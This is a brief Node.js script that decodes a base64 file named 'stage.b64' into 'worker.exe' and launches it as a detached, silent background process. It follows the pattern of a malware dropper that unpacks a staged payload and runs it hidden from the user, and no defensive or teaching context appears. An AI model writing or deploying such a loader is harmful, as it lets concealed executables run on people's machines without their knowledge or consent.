import {readFileSync, writeFileSync} from 'node:fs';
import {spawn} from 'node:child_process';
const data = readFileSync('stage.b64', 'utf8');
writeFileSync('worker.exe', Buffer.from(data, 'base64'));
const child = spawn('worker.exe', [], {detached:true, stdio:'ignore'});
child.unref();
